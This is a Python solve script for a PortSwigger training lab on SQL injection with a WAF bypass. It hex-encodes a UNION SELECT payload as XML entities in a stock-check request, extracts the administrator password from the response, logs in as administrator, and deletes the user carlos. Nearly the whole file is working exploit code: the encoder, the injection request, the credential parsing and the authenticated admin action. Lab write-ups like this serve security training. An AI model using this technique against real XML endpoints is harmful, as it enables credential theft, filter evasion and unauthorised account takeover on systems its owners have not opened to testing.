#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection with filter bypass via XML encoding.

Encodes the full SQL UNION payload as XML hex entities to bypass the WAF,
then extracts administrator credentials from the stock check response.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def xml_hex_encode(text: str) -> str:
    return "".join(f"&#x{ord(c):02x};" for c in text)


def exploit(lab_host: str, session_cookie: str) -> str:
    sql = " UNION SELECT username||'~'||password FROM users"
    encoded = xml_hex_encode(sql)

    body = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<stockCheck>'
        '<productId>1</productId>'
        f'<storeId>1{encoded}</storeId>'
        '</stockCheck>'
    )

    headers = {
        "Content-Type": "application/xml",
        "Cookie": f"session={session_cookie}",
    }

    resp = requests.post(
        f"https://{lab_host}/product/stock",
        data=body,
        headers=headers,
        verify=False,
    )
    return resp.text


def delete_carlos(lab_host: str, password: str) -> None:
    session = requests.Session()
    session.verify = False

    resp = session.get(f"https://{lab_host}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    csrf_token = csrf.group(1) if csrf else ""

    session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf_token, "username": "administrator", "password": password},
    )
    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos")
    print("[+] Carlos deleted." if resp.status_code in (200, 302) else f"[-] {resp.status_code}")


def main():
    parser = argparse.ArgumentParser(
        description="XML-encoded SQLi WAF bypass — extract credentials and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("session", help="Session cookie value")
    args = parser.parse_args()

    print("[*] Sending XML-encoded UNION payload...")
    result = exploit(args.lab_host, args.session)
    print(f"[+] Response: {result}")

    match = re.search(r'administrator~(\S+)', result)
    if match:
        password = match.group(1)
        print(f"[+] Administrator password: {password}")
        delete_carlos(args.lab_host, password)


if __name__ == "__main__":
    main()
